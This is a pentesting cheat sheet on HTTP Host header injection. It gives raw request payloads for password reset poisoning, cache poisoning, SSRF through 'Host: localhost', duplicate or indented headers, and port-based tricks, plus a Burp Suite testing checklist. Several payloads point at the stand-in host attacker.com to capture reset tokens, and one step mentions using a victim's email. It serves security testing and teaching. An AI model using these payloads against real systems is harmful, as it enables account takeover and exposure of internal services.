# 🏠 Host Header Injection

## Overview

The HTTP `Host` header specifies which virtual host the server should serve. When applications use the `Host` header value without validation, attackers can inject malicious values to manipulate application behavior.

---

## Password Reset Poisoning

```http
POST /forgot-password HTTP/1.1
Host: attacker.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```

If the application generates a reset link based on the `Host` header:

```
https://attacker.com/reset?token=SECRET_TOKEN
```

The victim clicks the link, and the token is captured by the attacker.

**Also try:**
```
Host: target.com
X-Forwarded-Host: attacker.com

Host: target.com
X-Host: attacker.com
```

---

## Web Cache Poisoning via Host Header

```http
GET / HTTP/1.1
Host: attacker.com
```

If the cache stores the response keyed on a subset of headers (not Host), other users may receive a response with attacker-controlled content.

---

## SSRF via Host Header

```http
GET /admin HTTP/1.1
Host: localhost
```

Some middleware routes requests to a backend based on the Host header — this may expose internal services.

---

## Bypassing Virtual Host Restrictions

```http
# Access an internal virtual host
GET / HTTP/1.1
Host: admin.internal.target.com
```

---

## Ambiguous Host Headers

```http
# Duplicate Host headers
Host: target.com
Host: attacker.com

# Indented Host header (HTTP/1.1 quirk)
GET / HTTP/1.1
    Host: attacker.com
Host: target.com
```

---

## Port-Based Injection

```http
Host: target.com:@attacker.com
Host: target.com: attacker.com
```

---

## Testing Process

1. Intercept a request in Burp Suite
2. Change the `Host` header to your Burp Collaborator URL
3. Submit a password reset for a test account
4. Check if the reset email contains your Collaborator URL
5. If yes, use victim's email as data

---

## Checklist

- [ ] Test password reset with modified `Host` header
- [ ] Test with `X-Forwarded-Host`, `X-Host`, `X-Original-Host`
- [ ] Test for web cache poisoning via Host header
- [ ] Try `Host: localhost` on admin endpoints
- [ ] Try duplicate or conflicting Host headers
- [ ] Check email templates for reflected Host header values

---

## References

- [PortSwigger Host Header Injection Labs](https://portswigger.net/web-security/host-header)
- [PayloadsAllTheThings - Host Header Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/HTTP%20Bypass/host-header-injection.md)
- [HackTricks - Host Header Attacks](https://book.hacktricks.xyz/pentesting-web/host-header-injection)
